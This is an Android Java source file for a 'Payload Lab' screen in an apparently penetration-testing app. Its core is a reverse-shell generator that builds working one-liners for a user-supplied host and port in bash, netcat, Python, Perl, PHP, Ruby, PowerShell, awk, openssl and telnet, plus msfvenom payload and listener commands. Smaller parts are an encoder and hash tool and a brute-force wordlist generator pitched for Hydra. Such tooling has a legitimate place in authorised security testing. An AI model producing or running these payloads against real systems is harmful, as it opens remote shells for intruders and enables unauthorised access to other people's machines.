package com.zalexdev.stryker.payloadlab;

import android.annotation.SuppressLint;
import android.content.Intent;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.util.Base64;
import android.view.LayoutInflater;
import android.view.View;
import android.view.ViewGroup;
import android.widget.TextView;

import androidx.annotation.NonNull;
import androidx.annotation.Nullable;
import androidx.fragment.app.Fragment;

import com.google.android.material.checkbox.MaterialCheckBox;
import com.google.android.material.textfield.TextInputEditText;
import com.zalexdev.stryker.R;
import com.zalexdev.stryker.utils.Core;

import java.io.File;
import java.io.FileOutputStream;
import java.net.URLDecoder;
import java.net.URLEncoder;
import java.security.MessageDigest;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

/**
 * Payload Lab — offline payload generation added in the EXTENDED build.
 * Reverse shells, encoders, digests and wordlists are produced entirely
 * in-app (no chroot, no VM, no root), so the module is equally powerful
 * on rooted and rootless devices.
 */
public class PayloadLabFragment extends Fragment {

    private Core core;
    private final Handler main = new Handler(Looper.getMainLooper());

    private TextInputEditText ipField;
    private TextInputEditText portField;
    private TextInputEditText typeField;
    private TextView payloadResult;

    private TextInputEditText encInput;
    private TextView encResult;

    private TextInputEditText wlPrefix;
    private TextInputEditText wlSuffix;
    private TextInputEditText wlMin;
    private TextInputEditText wlMax;
    private MaterialCheckBox wlLower;
    private MaterialCheckBox wlUpper;
    private MaterialCheckBox wlDigits;
    private MaterialCheckBox wlSymbols;
    private TextView wlResult;

    @Nullable
    @Override
    public View onCreateView(@NonNull LayoutInflater inflater,
                             @Nullable ViewGroup container,
                             @Nullable Bundle savedInstanceState) {
        return inflater.inflate(R.layout.fragment_payload_lab, container, false);
    }

    @Override
    public void onViewCreated(@NonNull View view, @Nullable Bundle savedInstanceState) {
        super.onViewCreated(view, savedInstanceState);
        core = new Core(requireContext());

        ipField = view.findViewById(R.id.payload_ip);
        portField = view.findViewById(R.id.payload_port);
        typeField = view.findViewById(R.id.payload_type);
        payloadResult = view.findViewById(R.id.payload_result);
        payloadResult.setText("Select a payload type and press Generate.\n" +
                "Types: bash, bashudp, nc, ncb, python, pythonw, perl, php, ruby,\n" +
                "powershell, awk, openssl, telnet, msfvenom");

        view.findViewById(R.id.payload_generate).setOnClickListener(v -> generatePayload());
        view.findViewById(R.id.payload_copy).setOnClickListener(v -> {
            String s = payloadResult.getText().toString();
            if (!s.isEmpty()) {
                core.copyToClipBoard(s);
                core.toaster("Payload copied");
            }
        });
        view.findViewById(R.id.payload_share).setOnClickListener(v -> share(payloadResult.getText().toString()));
        view.findViewById(R.id.payload_save).setOnClickListener(v -> saveToFile(payloadResult.getText().toString(), "payload"));

        encInput = view.findViewById(R.id.encoder_input);
        encResult = view.findViewById(R.id.encoder_result);
        view.findViewById(R.id.enc_b64e).setOnClickListener(v -> encode("b64e"));
        view.findViewById(R.id.enc_b64d).setOnClickListener(v -> encode("b64d"));
        view.findViewById(R.id.enc_urle).setOnClickListener(v -> encode("urle"));
        view.findViewById(R.id.enc_urld).setOnClickListener(v -> encode("urld"));
        view.findViewById(R.id.enc_hexe).setOnClickListener(v -> encode("hexe"));
        view.findViewById(R.id.enc_hash).setOnClickListener(v -> encode("hash"));
        encResult.setOnClickListener(v -> {
            String s = encResult.getText().toString();
            if (!s.isEmpty()) {
                core.copyToClipBoard(s);
                core.toaster("Copied");
            }
        });

        wlPrefix = view.findViewById(R.id.wordlist_prefix);
        wlSuffix = view.findViewById(R.id.wordlist_suffix);
        wlMin = view.findViewById(R.id.wordlist_min);
        wlMax = view.findViewById(R.id.wordlist_max);
        wlLower = view.findViewById(R.id.wordlist_lower);
        wlUpper = view.findViewById(R.id.wordlist_upper);
        wlDigits = view.findViewById(R.id.wordlist_digits);
        wlSymbols = view.findViewById(R.id.wordlist_symbols);
        wlResult = view.findViewById(R.id.wordlist_result);
        view.findViewById(R.id.wordlist_generate).setOnClickListener(v -> generateWordlist());
    }

    private void post(Runnable r) {
        main.post(() -> {
            if (isAdded()) r.run();
        });
    }

    /* ================================================================
     * REVERSE SHELL GENERATOR
     * ================================================================ */

    private void generatePayload() {
        String ip = text(ipField);
        String port = text(portField);
        String type = text(typeField).toLowerCase(Locale.US);
        if (ip.isEmpty()) {
            core.toaster("Enter LHOST (your IP)");
            return;
        }
        if (port.isEmpty()) port = "4444";
        String p;
        switch (type) {
            case "bash":
                p = "bash -i >& /dev/tcp/" + ip + "/" + port + " 0>&1";
                break;
            case "bashudp":
                p = "bash -i >& /dev/udp/" + ip + "/" + port + " 0>&1";
                break;
            case "nc":
                p = "nc -e /bin/sh " + ip + " " + port;
                break;
            case "ncb": // nc without -e (busybox friendly)
                p = "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc " + ip + " " + port + " >/tmp/f";
                break;
            case "python":
                p = "python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET," +
                        "socket.SOCK_STREAM);s.connect((\"" + ip + "\"," + port + "));" +
                        "os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);" +
                        "subprocess.call([\"/bin/sh\",\"-i\"])'";
                break;
            case "pythonw": // Windows python
                p = "python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"" + ip + "\"," +
                        port + "));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);" +
                        "subprocess.call([\"cmd.exe\"])'";
                break;
            case "perl":
                p = "perl -e 'use Socket;$i=\"" + ip + "\";$p=" + port + ";" +
                        "socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));" +
                        "if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");" +
                        "open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'";
                break;
            case "php":
                p = "php -r '$sock=fsockopen(\"" + ip + "\"," + port + ");" +
                        "exec(\"/bin/sh -i <&3 >&3 2>&3\");'";
                break;
            case "ruby":
                p = "ruby -rsocket -e'f=TCPSocket.open(\"" + ip + "\"," + port + ").to_i;" +
                        "exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'";
                break;
            case "powershell":
                p = "powershell -nop -c \"$c=New-Object Net.Sockets.TCPClient('" + ip + "'," + port + ");" +
                        "$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0)" +
                        "{;$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);" +
                        "$r=(iex $d 2>&1 | Out-String );$s.Write(([text.encoding]::ASCII.GetBytes($r)),0,$r.Length)}\"";
                break;
            case "awk":
                p = "awk 'BEGIN {s=\"/inet/tcp/0/" + ip + "/" + port + "\"; while(1) { do s |& getline c;" +
                        " while((c |& getline) > 0) print $0 |& s; close(c)}}'";
                break;
            case "openssl":
                p = "# attacker: openssl req -x509 -newkey rsa:2048 -keyout key.pem -out cert.pem -days 365 -nodes\n" +
                        "# attacker: openssl s_server -quiet -key key.pem -cert cert.pem -port " + port + "\n" +
                        "# target:\nmkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect " +
                        ip + ":" + port + " > /tmp/s; rm /tmp/s";
                break;
            case "telnet":
                p = "rm -f /tmp/p; mknod /tmp/p p && telnet " + ip + " " + port +
                        " 0</tmp/p | telnet " + ip + " " + port;
                break;
            case "msfvenom":
                p = "# Linux x64 ELF:\nmsfvenom -p linux/x64/shell_reverse_tcp LHOST=" + ip +
                        " LPORT=" + port + " -f elf -o shell.elf\n" +
                        "# Windows x64 EXE:\nmsfvenom -p windows/x64/shell_reverse_tcp LHOST=" + ip +
                        " LPORT=" + port + " -f exe -o shell.exe\n" +
                        "# Listener:\nmsfconsole -q -x \"use exploit/multi/handler;" +
                        "set payload linux/x64/shell_reverse_tcp;set LHOST " + ip + ";set LPORT " + port + ";run\"";
                break;
            default:
                core.toaster("Unknown type: " + type);
                return;
        }
        payloadResult.setText("# " + type + " → " + ip + ":" + port + "\n" + p);
    }

    private void share(String s) {
        if (s.isEmpty()) return;
        Intent send = new Intent(Intent.ACTION_SEND);
        send.setType("text/plain");
        send.putExtra(Intent.EXTRA_TEXT, s);
        startActivity(Intent.createChooser(send, "Share payload"));
    }

    private void saveToFile(final String content, final String kind) {
        if (content == null || content.isEmpty()) {
            core.toaster("Nothing to save");
            return;
        }
        new Thread(() -> {
            try {
                File dir = new File(core.getShareRoot());
                if (!dir.exists()) dir.mkdirs();
                File out = new File(dir, kind + "-" + stamp() + ".txt");
                FileOutputStream fos = new FileOutputStream(out);
                fos.write(content.getBytes("UTF-8"));
                fos.close();
                post(() -> core.toaster("Saved: " + out.getAbsolutePath()));
            } catch (Exception e) {
                post(() -> core.toaster("Save failed: " + e.getClass().getSimpleName()));
            }
        }, "payload-save").start();
    }

    /* ================================================================
     * ENCODERS & HASHES
     * ================================================================ */

    private void encode(String op) {
        String in = text(encInput);
        if (in.isEmpty()) {
            core.toaster("Enter some text first");
            return;
        }
        try {
            String out;
            switch (op) {
                case "b64e":
                    out = Base64.encodeToString(in.getBytes("UTF-8"), Base64.NO_WRAP);
                    break;
                case "b64d":
                    out = new String(Base64.decode(in.replaceAll("\\s", ""), Base64.DEFAULT), "UTF-8");
                    break;
                case "urle":
                    out = URLEncoder.encode(in, "UTF-8");
                    break;
                case "urld":
                    out = URLDecoder.decode(in, "UTF-8");
                    break;
                case "hexe":
                    byte[] b = in.getBytes("UTF-8");
                    StringBuilder hx = new StringBuilder();
                    for (byte x : b) hx.append(String.format(Locale.US, "%02x", x));
                    out = hx.toString();
                    break;
                case "hash":
                    out = "MD5:    " + digest(in, "MD5") + "\n"
                            + "SHA1:   " + digest(in, "SHA-1") + "\n"
                            + "SHA256: " + digest(in, "SHA-256") + "\n"
                            + "SHA512: " + digest(in, "SHA-512");
                    break;
                default:
                    return;
            }
            encResult.setText(out);
        } catch (Exception e) {
            encResult.setText("error: " + e.getClass().getSimpleName() + " (check input format)");
        }
    }

    private static String digest(String in, String algo) throws Exception {
        byte[] d = MessageDigest.getInstance(algo).digest(in.getBytes("UTF-8"));
        StringBuilder sb = new StringBuilder();
        for (byte x : d) sb.append(String.format(Locale.US, "%02x", x));
        return sb.toString();
    }

    /* ================================================================
     * WORDLIST GENERATOR — bounded brute-force mask generation.
     * ================================================================ */

    private void generateWordlist() {
        final String prefix = wlPrefix.getText() == null ? "" : wlPrefix.getText().toString();
        final String suffix = wlSuffix.getText() == null ? "" : wlSuffix.getText().toString();
        int min;
        int max;
        try {
            min = Integer.parseInt(text(wlMin));
            max = Integer.parseInt(text(wlMax));
        } catch (NumberFormatException e) {
            core.toaster("Lengths must be numbers");
            return;
        }
        if (min < 1 || max < min || max > 6) {
            core.toaster("Use lengths between 1 and 6");
            return;
        }
        StringBuilder charset = new StringBuilder();
        if (wlLower.isChecked()) charset.append("abcdefghijklmnopqrstuvwxyz");
        if (wlUpper.isChecked()) charset.append("ABCDEFGHIJKLMNOPQRSTUVWXYZ");
        if (wlDigits.isChecked()) charset.append("0123456789");
        if (wlSymbols.isChecked()) charset.append("!@#$%^&*");
        if (charset.length() == 0) {
            core.toaster("Pick at least one charset");
            return;
        }
        final String cs = charset.toString();
        final int fMin = min;
        final int fMax = max;
        wlResult.setText("generating…");
        new Thread(() -> {
            try {
                File dir = new File(core.getShareRoot());
                if (!dir.exists()) dir.mkdirs();
                final File out = new File(dir, "wordlist-" + stamp() + ".txt");
                FileOutputStream fos = new FileOutputStream(out);
                final long[] count = {0};
                final long LIMIT = 300000;
                StringBuilder line = new StringBuilder();
                for (int len = fMin; len <= fMax; len++) {
                    count[0] += writeCombos(fos, cs, len, prefix, suffix, line, count[0], LIMIT);
                    if (count[0] >= LIMIT) break;
                }
                fos.close();
                final long total = count[0];
                post(() -> wlResult.setText(total + " candidates written to:\n" + out.getAbsolutePath()
                        + (total >= LIMIT ? "\n(hit the 300k safety cap — narrow the mask)" : "")
                        + "\nUse it in WiFi wordlist picker or Hydra."));
            } catch (Exception e) {
                post(() -> wlResult.setText("error: " + e.getClass().getSimpleName()));
            }
        }, "wordlist-gen").start();
    }

    /** Iterative odometer over the charset — no recursion depth issues. */
    private static long writeCombos(FileOutputStream fos, String cs, int len, String prefix,
                                    String suffix, StringBuilder line, long already, long limit)
            throws Exception {
        int n = cs.length();
        int[] idx = new int[len];
        long written = 0;
        byte[] nl = "\n".getBytes("UTF-8");
        while (written + already < limit) {
            line.setLength(0);
            line.append(prefix);
            for (int i = 0; i < len; i++) line.append(cs.charAt(idx[i]));
            line.append(suffix);
            fos.write(line.toString().getBytes("UTF-8"));
            fos.write(nl);
            written++;
            int carry = len - 1;
            while (carry >= 0) {
                idx[carry]++;
                if (idx[carry] < n) break;
                idx[carry] = 0;
                carry--;
            }
            if (carry < 0) break;
        }
        return written;
    }

    @SuppressLint("SimpleDateFormat")
    private static String stamp() {
        return new SimpleDateFormat("yyyyMMdd-HHmmss").format(new Date());
    }

    private static String text(TextInputEditText t) {
        return t.getText() == null ? "" : t.getText().toString().trim();
    }
}
